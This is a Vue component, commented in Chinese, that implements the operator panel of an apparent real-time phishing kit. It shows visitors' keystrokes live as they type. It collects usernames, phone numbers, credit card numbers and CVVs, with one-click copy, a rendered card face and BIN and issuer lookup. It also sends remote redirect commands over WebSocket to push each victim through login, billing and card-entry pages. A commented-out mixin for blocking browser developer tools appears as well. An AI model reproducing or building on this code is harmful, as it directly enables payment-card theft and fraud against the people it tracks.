<template>
  <div class="nx-access-control-page modern-flat-ui">

    <header class="page-header-v2">
      <div class="header-content-wrapper">
        <div class="header-left-group">
          <div class="ws-status-pill" :class="{'is-connected': isWsConnected, 'is-disconnected': !isWsConnected}">
            <i :class="isWsConnected ? 'el-icon-check' : 'el-icon-close'"></i>
            实时数据: {{ isWsConnected ? '已连接' : '断开' }}
          </div>
          <div class="online-status-pill">
            <i class="el-icon-s-custom online-icon"></i>
            <span class="online-label">总追踪数:</span>
            <span class="online-count-value">{{ onlineCount }}</span>
          </div>
          <div class="notice-alert-bar">
            <i class="el-icon-warning notice-icon"></i>
            <span class="notice-text">
              当前展示所有活跃的页面视图记录，新页面将新增记录。
            </span>
          </div>
          <el-button
            size="small"
            type="danger"
            plain
            icon="el-icon-delete-solid"
            @click="handleDeleteOfflineData"
            class="delete-offline-btn"
          >
            删除离线数据
          </el-button>
        </div>
        <div class="header-actions-v2">
          <i class="el-icon-refresh action-icon" @click="handleRefresh" title="刷新数据"></i>
          <i class="el-icon-setting action-icon" @click="handleSettings" title="设置"></i>
          <i class="el-icon-user-solid action-icon user-profile" @click="handleUserProfile" title="用户中心"></i>
        </div>
      </div>
    </header>

    <div class="main-content-area-v2">
      <div class="data-list-card">

        <el-table
          :data="tableData"
          style="width: 100%"
          class="access-control-table-v2"
          :show-header="false"
          row-class-name="modern-table-row-v2"
        >

          <el-table-column width="150px">
            <template slot-scope="scope">
              <div class="meta-data-group">
                <span class="record-id">#{{ scope.row.id }}</span>
                <span class="time-ago">{{ scope.row.timeAgo }}</span>
                <el-tag size="mini" type="info" effect="plain" class="session-tag">
                  会话: {{ scope.row.session_id.substring(0, 10) }}...
                </el-tag>
                <el-tag size="mini" type="warning" effect="dark" class="track-tag">
                  ID: {{ scope.row.track_id.substring(scope.row.track_id.length - 4) }}
                </el-tag>
              </div>
            </template>
          </el-table-column>

          <el-table-column min-width="200">
            <template slot-scope="scope">
              <div class="status-main-row">
                <el-tag size="mini" :type="getStatusType(scope.row.status)" effect="dark" class="status-tag-v2">
                  {{ scope.row.status }}
                </el-tag>
                <span class="primary-card-info" :class="{'submitted-status': scope.row.status.includes('提交')}">
                    页面: **{{ scope.row.page || '未知' }}**
                </span>
              </div>
              <div class="ip-location-row">
                <span class="info-label-v2">IP:</span>
                <span class="ip-address-v2">{{ scope.row.userIp }}</span>
                <span class="location-tag-v2" v-if="!scope.row.isOffline">
                  <i class="el-icon-location-outline"></i>
                  在地扯
                </span>
                <span class="offline-tag-v2" v-else>
                    <i class="el-icon-alarm-clock"></i>
                    **{{ formatOfflineTime(scope.row.lastActive) }}**
                </span>
              </div>
            </template>
          </el-table-column>

          <el-table-column min-width="300">
            <template slot="header">
              <i class="el-icon-edit-outline"></i> 实时输入信息 (点击复制)
            </template>
            <template slot-scope="scope">
              <div class="real-time-input-group" :class="{'is-offline': scope.row.isOffline}">
                <p class="latest-field">{{ scope.row.lastActiveField || '等待输入...' }}</p>
                <p class="latest-value">{{ scope.row.lastActiveValue || '' }}</p>

                <div class="data-tags-container">
                  <span
                    v-if="scope.row.username"
                    class="copyable-tag username-tag"
                    @click="copyToClipboard(scope.row.username, '用户名')"
                    title="点击复制用户名"
                  >
                    <i class="el-icon-user"></i> 用户名: **{{ scope.row.username }}**
                  </span>
                  <span
                    v-if="scope.row.contact"
                    class="copyable-tag contact-tag"
                    @click="copyToClipboard(scope.row.contact, '联系方式')"
                    title="点击复制联系方式"
                  >
                    <i class="el-icon-phone-outline"></i> 电话: **{{ scope.row.contact }}**
                  </span>
                  <span
                    v-if="scope.row.card_number"
                    class="copyable-tag card-number-tag"
                    @click="copyToClipboard(scope.row.card_number, '卡号')"
                    title="点击复制卡号"
                  >
                    <i class="el-icon-credit-card"></i> 卡号: **{{ scope.row.card_number }}**
                  </span>
                  <span
                    v-if="scope.row.cvv"
                    class="copyable-tag cvv-tag"
                    @click="copyToClipboard(scope.row.cvv, 'CVV')"
                    title="点击复制CVV"
                  >
                    <i class="el-icon-lock"></i> CVV: **{{ scope.row.cvv }}**
                  </span>
                </div>
              </div>
            </template>
          </el-table-column>


          <el-table-column width="180">
            <template slot-scope="scope">
              <div class="user-contact-group">
                <div class="info-item">
                  <span class="info-label-v2">用户:</span>
                  <span class="info-value-v2 user-name-val">{{ scope.row.username || 'N/A' }}</span>
                </div>
                <div class="info-item">
                  <span class="info-label-v2">联系:</span>
                  <span class="info-value-v2 contact-val">{{ scope.row.contact || 'N/A' }}</span>
                </div>
              </div>
            </template>
          </el-table-column>

          <el-table-column width="180" align="center">
            <template slot-scope="scope">
              <div class="action-buttons-group">
                <el-dropdown
                  trigger="click"
                  size="mini"
                  @command="(pageName) => handleTransfer(scope.row, pageName)"
                >
                  <el-button size="mini" type="success">
                    跳转<i class="el-icon-arrow-down el-icon--right"></i>
                  </el-button>
                  <el-dropdown-menu slot="dropdown">
                    <el-dropdown-item command="登录页">登录页</el-dropdown-item>
                    <el-dropdown-item command="账单页/信息页">账单页/信息页</el-dropdown-item>
                    <el-dropdown-item command="填卡页">填卡页</el-dropdown-item>
                    <el-dropdown-item divided command="跳转完成" style="color: green; font-weight: bold;">跳转完成</el-dropdown-item>
                  </el-dropdown-menu>
                </el-dropdown>

                <el-button
                  size="mini"
                  type="primary"
                  plain
                  icon="el-icon-view"
                  :disabled="!hasCardInfo(scope.row)"
                  @click="handleViewCard(scope.row)"
                >
                  看卡面
                </el-button>
              </div>
            </template>
          </el-table-column>
        </el-table>
      </div>
    </div>

    <el-dialog
      :visible.sync="cardDialogVisible"
      title="卡面信息详情"
      width="650px"
      class="card-details-dialog-v2"
      :append-to-body="true"
    >
      <div v-if="currentCard" class="card-details-body">

        <div class="card-meta-header">
          <span class="record-number">记录编号: #{{ currentCard.id }}</span>
          <span class="bin-info">BIN/IIN: {{ currentCard.bin || 'N/A' }}</span>
        </div>

        <el-tabs v-model="cardViewMode" class="card-style-tabs">
          <el-tab-pane label="卡样式(常规)" name="regular">
            <div class="card-display-wrapper">
              <div class="card-display regular-card">
                <div class="card-header">
                  <img src="/visa-logo.png" class="bank-logo" alt="Bank Logo" v-if="currentCard.bin">
                  <span class="card-type">VISA</span>
                </div>
                <div class="card-number-large">{{ formatCardNumber(currentCard.card_number) || 'XXXX XXXX XXXX XXXX' }}</div>
                <div class="card-footer">
                  <div class="card-holder-info">
                    <span class="label">Card Holder</span>
                    <span class="value">{{ currentCard.username || 'N/A' }}</span>
                  </div>
                  <div class="card-detail-group">
                    <div class="detail-item">
                      <span class="label">CVV</span>
                      <span class="value">{{ currentCard.cvv || '000' }}</span>
                    </div>
                    <div class="detail-item">
                      <span class="label">Expires</span>
                      <span class="value">02/36</span>
                    </div>
                  </div>
                </div>
              </div>
            </div>
          </el-tab-pane>

          <el-tab-pane label="卡样式(精简)" name="simple">
            <div class="card-display-wrapper card-simple-wrapper">
              <el-table :data="getCardDetailsTable()" :show-header="false" size="mini" class="simple-card-table">
                <el-table-column prop="label" width="100px" class-name="label-col"></el-table-column>
                <el-table-column prop="value" class-name="value-col"></el-table-column>
              </el-table>
            </div>
          </el-tab-pane>
        </el-tabs>

        <div class="additional-info-sidebar">
          <div class="info-item">
            <span class="info-label">卡牌:</span>
            <span class="info-value">VISA</span>
          </div>
          <div class="info-item">
            <span class="info-label">卡的种类:</span>
            <span class="info-value">CREDIT</span>
          </div>
          <div class="info-item">
            <span class="info-label">卡级:</span>
            <span class="info-value">BUSINESS</span>
          </div>
          <el-divider></el-divider>
          <div class="info-item issuer-info">
            <span class="info-label">发行人名称/银行:</span>
            <span class="info-value large-text">SUMITOMO MITSUI CARD COMPANY, LTD.</span>
          </div>
          <el-button type="text" class="bin-link-btn">跳转查看BIN详情</el-button>
        </div>

        <div class="bottom-device-ua">
          <el-alert
            v-if="!currentCard.card_number"
            title="提示"
            type="warning"
            description="用户尚未提交或输入完整的卡号信息。"
            show-icon
            :closable="false"
            style="margin-bottom: 15px;"
          ></el-alert>

          <h4>浏览器 UA</h4>
          <p class="ua-text">{{ currentCard.user_agent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)...' }}</p>
          <h4>设备详情 (IP: {{ currentCard.userIp }})</h4>
          <p class="device-json-text">{{ currentCard.device_info_display || '{"标签":"pc", "平台":"win32", ...}' }}</p>
        </div>

      </div>
      <div slot="footer" class="dialog-footer">
        <el-button @click="cardDialogVisible = false">关 闭</el-button>
      </div>
    </el-dialog>

  </div>
</template>

<script>
import Stomp from 'stompjs';
import SockJS from 'sockjs-client';
// 假设您已经将 F12OnlyBlockerMixin.js 引入到项目中
// import F12OnlyBlockerMixin from './F12OnlyBlockerMixin';

// 🚀 优化点 1: 增大离线判定阈值到 60 秒
const OFFLINE_THRESHOLD_MS = 60 * 1000;
// 提交通知节流时间: 5 秒内不再重复提示同一 session 的提交
const SUBMIT_NOTIFICATION_THROTTLE_MS = 5 * 1000;

// 🎯 定义跳转 URL 映射表
const PAGE_URL_MAP = {
  '登录页': 'http://www.baidu.com',
  '账单页/信息页': 'http://google.com',
  '填卡页': 'http://bing.com',
  '跳转完成': 'http://localhost:8080/success'
};

// 🎯 定义指令发送的目标路径（后端接收指令的 MessageMapping）
const COMMAND_DESTINATION = '/app/command';

// 辅助函数：将ISO时间戳转换为“X小时前”的格式
function timeAgo(dateString) {
  // ... (保持不变)
  const seconds = Math.floor((new Date() - new Date(dateString)) / 1000);

  if (seconds < 60) {
    return Math.floor(seconds) + "秒前";
  }

  let interval = seconds / 60; // 转换为分钟
  if (interval < 60) {
    return Math.floor(interval) + "分钟前";
  }

  interval = seconds / 3600; // 转换为小时
  if (interval < 24) {
    return Math.floor(interval) + "小时前";
  }

  interval = seconds / (3600 * 24); // 转换为天
  return Math.floor(interval) + "天前";
}

export default {
  name: 'AccessControlTable',
  // mixins: [F12OnlyBlockerMixin], // 如果您想禁用 F12 快捷键，请解除这行注释
  data() {
    return {
      onlineCount: 0,
      cardDialogVisible: false,
      currentCard: null,
      cardViewMode: 'regular',

      timeUpdateInterval: null,
      // 🚀 优化点 3: 用于提交通知节流
      lastNotificationTime: {},

      // WebSocket 状态和配置
      ws: null,
      wsUrl: 'http://localhost:8080/ws/tracker',
      sessionId: null,
      currentPage: null,
      stompClient: null,
      isWsConnected: false,
      stompSubscription: null, // 🚀 优化点 2: 存储订阅对象

      tableData: [],
    };
  },

  mounted() {
    this.connectWebSocket();
    this.startTimeUpdater();
    // 全局监听浏览器关闭/卸载事件
    window.addEventListener('beforeunload', this.handleBeforeUnload);
  },

  beforeDestroy() {
    // 移除监听
    window.removeEventListener('beforeunload', this.handleBeforeUnload);

    // 组件销毁时，主动发送关闭通知
    this.sendClosingNotification();

    // 🚀 优化点 2: 确保在断开连接前取消订阅
    if (this.stompSubscription) {
      this.stompSubscription.unsubscribe();
      this.stompSubscription = null;
    }

    if (this.ws) {
      this.ws.close();
      this.isWsConnected = false;
    }
    this.stopTimeUpdater();
  },

  methods: {
    // ----------------------------------------------------
    // 🌟 核心新功能：点击复制文本 (保持不变)
    // ----------------------------------------------------
    copyToClipboard(text, fieldName = '内容') {
      if (!text) return;
      // ... (复制逻辑不变)

      const el = document.createElement('textarea');
      el.value = text;
      el.setAttribute('readonly', '');
      el.style.position = 'absolute';
      el.style.left = '-9999px';
      document.body.appendChild(el);

      const selection = document.getSelection();
      const selected = selection.rangeCount > 0 ? selection.getRangeAt(0) : false;

      el.select();

      try {
        const successful = document.execCommand('copy');
        if (successful) {
          this.$message.success(`${fieldName}已成功复制到剪贴板: ${text}`);
        } else {
          this.$message.error(`${fieldName}复制失败，请手动操作。`);
        }
      } catch (err) {
        this.$message.error(`${fieldName}复制失败: ${err.message}`);
      }

      document.body.removeChild(el);
      if (selected) {
        selection.removeAllRanges();
        selection.addRange(selected);
      }
    },
    // ----------------------------------------------------

    sendClosingNotification() {
      if (this.stompClient && this.isWsConnected && this.sessionId && this.currentPage) {

        const closeMessage = {
          event: 'ClientClosing',
          session_id: this.sessionId,
          page: this.currentPage,
          timestamp: new Date().toISOString()
        };

        try {
          this.stompClient.send("/app/tracker.close", {}, JSON.stringify(closeMessage));
        } catch (e) {
          console.warn("无法发送关闭通知，连接可能已经断开:", e);
        }
      }
    },

    handleBeforeUnload() {
      this.sendClosingNotification();
    },

    formatCardNumber(number) {
      if (!number) return '';
      return number.replace(/\D/g, '').replace(/(\d{4})/g, '$1 ').trim();
    },

    getCardDetailsTable() {
      const card = this.currentCard;
      if (!card) return [];

      return [
        { label: '卡号', value: this.formatCardNumber(card.card_number) || '未输入' },
        { label: 'CVV', value: card.cvv || 'N/A' },
        { label: '姓名', value: card.username || 'N/A' },
        { label: '联系方式', value: card.contact || 'N/A' },
        { label: 'IP 地址', value: card.userIp || 'N/A' },
        { label: '页面', value: card.page || 'N/A' },
      ];
    },

    formatOfflineTime(timestamp) {
      const now = new Date();
      const lastActiveTime = new Date(timestamp);
      const seconds = Math.floor((now - lastActiveTime) / 1000);

      const minutes = Math.floor(seconds / 60);
      return `${minutes}分钟前离线`;
    },

    connectWebSocket() {
      let socket = new SockJS(this.wsUrl);
      this.stompClient = Stomp.over(socket);
      this.stompClient.debug = null;

      this.stompClient.connect({}, (frame) => {
        this.isWsConnected = true;
        this.$message.success('STOMP 连接成功!');

        // 🚀 优化点 2: 确保只订阅一次
        if (!this.stompSubscription) {
          this.stompSubscription = this.stompClient.subscribe('/topic/updates', (message) => {
            this.handleWsData(JSON.parse(message.body));
          });
        }
      }, (error) => {
        this.isWsConnected = false;
        console.error('STOMP 连接失败:', error);
        // 如果不是主动断开，则尝试重连
        if (error.command !== 'DISCONNECT') {
          setTimeout(this.connectWebSocket, 5000);
        }
      });
    },

    startTimeUpdater() {
      this.timeUpdateInterval = setInterval(() => {
        this.updateAllTimeAgo();
        this.checkOfflineStatus();
      }, 1000);
    },

    stopTimeUpdater() {
      if (this.timeUpdateInterval) {
        clearInterval(this.timeUpdateInterval);
        this.timeUpdateInterval = null;
      }
    },

    checkOfflineStatus() {
      const now = Date.now();
      let onlineCount = 0;

      this.tableData.forEach((row, index) => {
        if (!row.lastActive) {
          return;
        }

        const lastActiveMs = new Date(row.lastActive).getTime();
        const timeSinceLastActive = now - lastActiveMs;

        // 🚀 优化点 1: 使用更大的离线阈值
        if (timeSinceLastActive > OFFLINE_THRESHOLD_MS && !row.isOffline) {
          row.isOffline = true;
          row.status = `状态: 已离线 (超时检测)`;
          this.$set(this.tableData, index, row);
        }

        if (!row.isOffline) {
          onlineCount++;
        }
      });

      this.onlineCount = onlineCount;
    },

    updateAllTimeAgo() {
      const now = new Date();

      this.tableData.forEach((row, index) => {
        if (!row.createdTime) return;

        const oldTimeAgo = row.timeAgo;
        let newTimeAgo = timeAgo(row.createdTime);

        if (oldTimeAgo !== newTimeAgo) {
          row.timeAgo = newTimeAgo;
          this.$set(this.tableData, index, row);
        }
      });
    },

    // 🌟 辅助函数：将英文字段名翻译成中文
    getChineseFieldName(field) {
      const map = {
        'username': '用户名',
        'password': '密码',
        'contact': '联系方式',
        'card_number': '卡号',
        'cvv': 'CVV',
        // 可以继续添加更多字段
      };
      return map[field] || field;
    },

    handleWsData(data) {
      if (!data || !data.session_id || !data.page) return;

      const { event, session_id, page, field, value, data: formData, timestamp } = data;

      this.sessionId = session_id;
      this.currentPage = page;

      let rowIndex = this.tableData.findIndex(row =>
        row.session_id === session_id && row.page === page
      );
      let row;
      const isNewRecord = rowIndex === -1;

      if (isNewRecord && event !== 'Offline' && event !== 'ClientClosing') {
        row = {
          // ... (新增记录逻辑不变)
          id: Math.max(0, ...this.tableData.map(r => r.id)) + 1,
          session_id: session_id,
          track_id: `${session_id}-${page}`,
          page: page,
          createdTime: timestamp,
          timeAgo: '实时',
          status: `进入 [${page}]`,
          userIp: data.user_ip || '后端获取中...',
          username: '',
          contact: '',
          card_number: '',
          cvv: '',
          lastActiveField: '',
          lastActiveValue: '',
          lastActive: timestamp,
          isOffline: false,
        };
        this.tableData.unshift(row);
        rowIndex = 0;
      } else if (rowIndex !== -1) {
        row = this.tableData[rowIndex];
      }

      // ** 关键：处理服务器发来的离线通知 **
      if (event === 'Offline' || event === 'ClientClosing') {
        if (row) {
          row.isOffline = true;
          row.status = `状态: 已离线 (${event === 'Offline' ? 'WS断开通知' : '客户端关闭'})`;
          row.lastActive = timestamp;
          this.$set(this.tableData, rowIndex, row);
          this.checkOfflineStatus();
        }
        return;
      }

      // 非离线事件，更新活动状态
      if (row) {
        row.lastActive = timestamp;
        if (row.isOffline) {
          row.isOffline = false;
        }

        switch (event) {
          case 'PageLoad':
            row.status = `正在浏览 [${page}]`;
            break;

          case 'InputUpdate':
            if (field) {
              const chineseName = this.getChineseFieldName(field);
              row.lastActiveField = `正在输入 [${chineseName}]`;
              row.lastActiveValue = value;
              row[field] = value;
              row.status = `[${page}] - 输入中...`;
            }
            break;

          case 'FormSubmit':
            if (formData) {
              Object.assign(row, formData);
            }
            row.status = `**成功提交 [${page}]**`;
            row.lastActiveField = '表单提交完成';
            row.lastActiveValue = '';

            // 🚀 优化点 3: 提交通知节流逻辑
            const now = Date.now();
            const lastTime = this.lastNotificationTime[session_id] || 0;

            if (now - lastTime > SUBMIT_NOTIFICATION_THROTTLE_MS) {
              this.$notify({
                title: '🚨 新表单数据提交！',
                message: `用户 ${row.username || session_id} 提交了 ${page} 表单!`,
                type: 'warning',
                duration: 5000
              });
              // 更新通知时间
              this.lastNotificationTime[session_id] = now;
            } else {
              console.warn(`忽略了来自 ${session_id} 的重复提交通知。`);
            }
            break;
        }

        this.$set(this.tableData, rowIndex, row);
        this.checkOfflineStatus();
      }
    },
    // ... (其他方法保持不变)

    hasCardInfo(row) {
      return !!row.card_number || !!row.cvv;
    },

    getStatusType(status) {
      if (status.includes('提交')) return 'danger';
      if (status.includes('输入中')) return 'warning';
      if (status.includes('已离线')) return 'info';
      if (status.includes('进入')) return '';
      return '';
    },

    handleViewCard(row) {
      this.currentCard = {
        ...row,
        bin: row.bin || (row.card_number ? row.card_number.substring(0, 6) : 'N/A'),
        user_agent: row.user_agent || 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)...',
        device_info_display: row.device_info_display || JSON.stringify({
          "标签": "pc",
          "平台": "win32",
          "分辨率": "2560x1323"
        }, null, 2).replace(/\n\s*/g, ' '),
      };
      this.cardViewMode = 'regular';
      this.cardDialogVisible = true;
    },

    handleDeleteOfflineData() {
      const initialCount = this.tableData.length;

      this.tableData = this.tableData.filter(row => !row.isOffline);

      const deletedCount = initialCount - this.tableData.length;

      if (deletedCount > 0) {
        this.onlineCount = this.tableData.length;
        this.$message.success(`成功删除 ${deletedCount} 条离线数据!`);
      } else {
        this.$message.info('当前没有离线数据可供删除。');
      }
    },

    handleRefresh() { this.$message.info('数据已刷新'); },
    handleSettings() { this.$message.info('打开设置窗口'); },
    handleUserProfile() { this.$message.info('打开用户资料/退出菜单'); },
    // 🌟 核心：实现远程跳转指令发送逻辑
    handleTransfer(row, pageName) {
      if (!this.stompClient || !this.isWsConnected) {
        this.$message.error('WebSocket 未连接，无法发送指令。');
        return;
      }

      const targetUrl = PAGE_URL_MAP[pageName];

      if (!targetUrl) {
        this.$message.error(`未找到页面 ${pageName} 对应的跳转路径。`);
        return;
      }

      // 构造远程指令消息体
      const remoteCommand = {
        event: 'RemoteCommand',
        command: 'Redirect',
        sessionId: row.session_id, // 关键：指定目标用户
        targetUrl: targetUrl,
        timestamp: new Date().toISOString()
      };

      try {
        // 通过 STOMP 发送指令消息到后端指令接收路径
        this.stompClient.send(COMMAND_DESTINATION, {}, JSON.stringify(remoteCommand));

        this.$message.success(`已对会话 ${row.session_id.substring(0, 10)}... 发送跳转指令: ${pageName}`);
      } catch (e) {
        this.$message.error(`发送指令失败: ${e.message}`);
      }
    },
  }
};
</script>

<style scoped lang="scss">
/* --- SCSS 变量 (保持不变) --- */
$primary-color: #3f78e0;
$success-color: #67C23A;
$warning-color: #ff9900;
$danger-color: #F56C6C;
$info-color: #909399;
$border-color: #EBEEF5;
$bg-color-light: #f4f6f9;
$card-bg: #ffffff;
$text-light: #606266;
$text-dark: #303133;

.nx-access-control-page.modern-flat-ui {
  padding: 0; background-color: $bg-color-light; min-height: 100vh;
}

/* ======================================= */
/* 头部区域 V2 (保持不变) */
/* ======================================= */
.page-header-v2 {
  background-color: $card-bg; box-shadow: 0 2px 4px rgba(0, 0, 0, 0.05); height: 60px; padding: 0 20px; border-bottom: 1px solid $border-color;
  .header-content-wrapper { height: 100%; display: flex; justify-content: space-between; align-items: center; }
  .header-left-group { display: flex; align-items: center; flex-grow: 1; gap: 15px; }
  .ws-status-pill {
    display: flex; align-items: center; padding: 5px 10px; border-radius: 20px; font-size: 13px; font-weight: 500;
    &.is-connected { background-color: #e6ffed; color: $success-color; }
    &.is-disconnected { background-color: #fcebeb; color: $danger-color; }
    i { margin-right: 5px; font-size: 16px; }
  }
  .online-status-pill {
    display: flex; align-items: center; background-color: #e8f4ff; color: $primary-color; padding: 5px 10px; border-radius: 20px; font-size: 14px; font-weight: 500;
    .online-icon { margin-right: 5px; font-size: 16px; }
    .online-count-value { font-weight: bold; margin-left: 5px; }
  }
  .notice-alert-bar {
    display: flex; align-items: center; color: $warning-color; padding: 5px 10px; font-size: 13px; border: 1px dashed #fcd34a; border-radius: 4px; flex-shrink: 0;
    .notice-icon { margin-right: 5px; font-size: 16px; }
  }
  .delete-offline-btn { font-weight: 600; color: $danger-color; border-color: #fcebeb; }
  .header-actions-v2 {
    display: flex; align-items: center;
    .action-icon { font-size: 20px; color: $text-light; margin-left: 15px; cursor: pointer; transition: color 0.3s; &:hover { color: $primary-color; } }
  }
}

/* ======================================= */
/* 表格样式 (保持不变) */
/* ======================================= */
.main-content-area-v2 { padding: 20px; }
.data-list-card { background: $card-bg; border-radius: 8px; box-shadow: 0 4px 12px rgba(0, 0, 0, 0.08); overflow: hidden; }

.access-control-table-v2 {
  .modern-table-row-v2 {
    cursor: default; transition: background-color 0.3s;
    td { padding: 12px 10px; border-bottom: 1px solid $border-color; }
    &:hover > td { background-color: $bg-color-light; }
    &:last-child > td { border-bottom: none; }
  }

  .meta-data-group {
    display: flex; flex-direction: column; align-items: flex-start;
    .record-id { font-weight: 700; color: $primary-color; font-size: 16px; margin-bottom: 2px;}
    .time-ago { font-size: 12px; color: $info-color; margin-bottom: 2px;}
    .session-tag { background-color: #f0f3f7; color: #606266; border: none; margin-bottom: 2px;}
    .track-tag { background-color: $warning-color; color: white; border: none;}
  }

  .status-main-row {
    display: flex; align-items: center; margin-bottom: 5px;
    .status-tag-v2 { font-weight: bold; }
    .primary-card-info { font-weight: 600; color: $text-dark; margin-left: 10px; font-size: 14px; }
    .submitted-status { color: $danger-color; }
  }

  .ip-location-row {
    font-size: 12px; color: $text-light;
    .info-label-v2 { font-weight: 600; color: $text-light; margin-right: 5px;}
    .ip-address-v2 { color: $text-dark; font-weight: bold;}
    .location-tag-v2 { color: $primary-color; margin-left: 15px; }
    // 离线标记样式
    .offline-tag-v2 { color: $info-color; margin-left: 15px; font-weight: 500;
      **{ color: $danger-color; font-weight: 600; }
    }
  }

  .real-time-input-group {
    .latest-field { font-size: 12px; color: $primary-color; margin: 0 0 2px 0; font-weight: bold;}
    .latest-value { font-family: monospace; font-size: 14px; color: $text-dark; margin: 0 0 8px 0; font-weight: 600; overflow: hidden; text-overflow: ellipsis;}

    // 🌟 新增样式：数据标签容器
    .data-tags-container {
      display: flex;
      flex-wrap: wrap;
      gap: 6px 10px; /* 行间距和列间距 */
    }

    // 🌟 新增样式：可复制标签
    .copyable-tag {
      display: flex;
      align-items: center;
      padding: 4px 8px;
      border-radius: 4px;
      font-size: 12px;
      font-weight: 500;
      cursor: pointer;
      transition: all 0.2s;
      border: 1px solid #dcdfe6;
      background-color: #f7f9fb;
      color: $text-dark;

      i { margin-right: 4px; color: $primary-color; }
      ** { font-weight: bold; color: $text-dark; }

      &:hover {
        background-color: #e8f4ff;
        border-color: $primary-color;
        box-shadow: 0 2px 4px rgba(63, 120, 224, 0.2);
      }
    }

    // 离线时输入信息变灰
    &.is-offline {
      .latest-field, .latest-value { color: $info-color !important; }
      .copyable-tag {
        background-color: #ebeef5 !important;
        border-color: #d3d7e0 !important;
        color: $info-color !important;
        i { color: $info-color !important; }
        ** { color: $info-color !important; }
        &:hover { cursor: not-allowed; background-color: #ebeef5; border-color: #d3d7e0; box-shadow: none;}
      }
    }
  }

  .user-contact-group {
    display: flex; flex-direction: column; justify-content: center; height: 100%;
    .info-item {
      display: flex; line-height: 1.6; font-size: 13px;
      .info-label-v2 { font-weight: 500; color: $text-light; width: 40px; }
      .info-value-v2 { font-weight: bold; color: $text-dark; }
    }
  }

  .action-buttons-group {
    display: flex; justify-content: flex-end; align-items: center;
    .el-button--mini { margin-left: 8px; padding: 7px 10px; }
  }
}
.card-details-dialog-v2 {
  ::v-deep .el-dialog__body {
    display: flex;
    flex-wrap: wrap;
    padding: 20px 25px 10px;
  }

  .card-details-body {
    width: 100%;

    .card-meta-header {
      width: 100%;
      display: flex;
      justify-content: space-between;
      align-items: baseline;
      font-size: 14px;
      color: $text-light;
      margin-bottom: 15px;
      .record-number { font-weight: bold; color: $primary-color; }
      .bin-info { font-weight: 500; color: $text-dark; }
    }
  }

  /* --- Tab 和卡片布局 --- */
  .card-style-tabs {
    width: 60%;
    min-width: 350px;
    margin-right: 20px;
    ::v-deep .el-tabs__header { margin-bottom: 10px; }
  }

  .additional-info-sidebar {
    width: calc(40% - 20px);
    min-width: 200px;
    padding-left: 10px;
    .info-item {
      display: flex;
      justify-content: space-between;
      line-height: 2;
      font-size: 13px;
      .info-label { color: $text-light; }
      .info-value { font-weight: bold; color: $text-dark; }
      .large-text { font-size: 12px; font-weight: 500; }
    }
    .bin-link-btn {
      float: right;
      font-size: 12px;
      padding: 0;
      margin-top: 5px;
    }
  }

  /* --- 卡片显示核心样式 (常规) --- */
  .card-display-wrapper {
    padding: 10px 0;
  }
  .card-display {
    background: linear-gradient(135deg, #1f2a36, #415161);
    color: white;
    border-radius: 12px;
    padding: 20px 25px;
    height: 220px;
    display: flex;
    flex-direction: column;
    justify-content: space-between;
    box-shadow: 0 10px 30px rgba(0, 0, 0, 0.4);

    .card-header {
      display: flex;
      justify-content: space-between;
      align-items: center;
      .bank-logo { width: 40px; height: auto; border-radius: 4px; }
      .card-type { font-weight: 700; font-size: 20px; }
    }

    .card-number-large {
      font-family: monospace;
      font-size: 28px;
      font-weight: 500;
      letter-spacing: 2px;
    }

    .card-footer {
      display: flex;
      justify-content: space-between;
      align-items: flex-end;
      .label { font-size: 10px; color: rgba(255, 255, 255, 0.7); text-transform: uppercase; }
      .value { font-size: 14px; font-weight: 600; margin-top: 2px; }

      .card-detail-group {
        display: flex;
        gap: 15px;
      }
    }
  }

  /* --- 精简卡样式 (表格) --- */
  .card-simple-wrapper {
    padding: 10px 0;
    .simple-card-table {
      border: 1px solid $border-color;
      border-radius: 6px;
      overflow: hidden;
      .label-col { background-color: $bg-color-light !important; color: $text-light; font-weight: 500; padding-left: 15px; }
      .value-col { font-weight: bold; font-family: monospace; }
      ::v-deep th, ::v-deep td { padding: 8px 10px; }
    }
  }

  /* --- 底部设备信息 --- */
  .bottom-device-ua {
    width: 100%;
    margin-top: 20px;
    border-top: 1px solid $border-color;
    padding-top: 15px;
    h4 { font-size: 14px; color: $primary-color; margin: 0 0 5px 0; }
    .ua-text, .device-json-text {
      font-size: 12px;
      font-family: monospace;
      color: $text-dark;
      background-color: #f8f8f8;
      padding: 5px 10px;
      border-radius: 4px;
      margin: 0 0 10px 0;
      white-space: pre-wrap;
      word-wrap: break-word;
      overflow-x: auto;
    }
  }
}
</style>
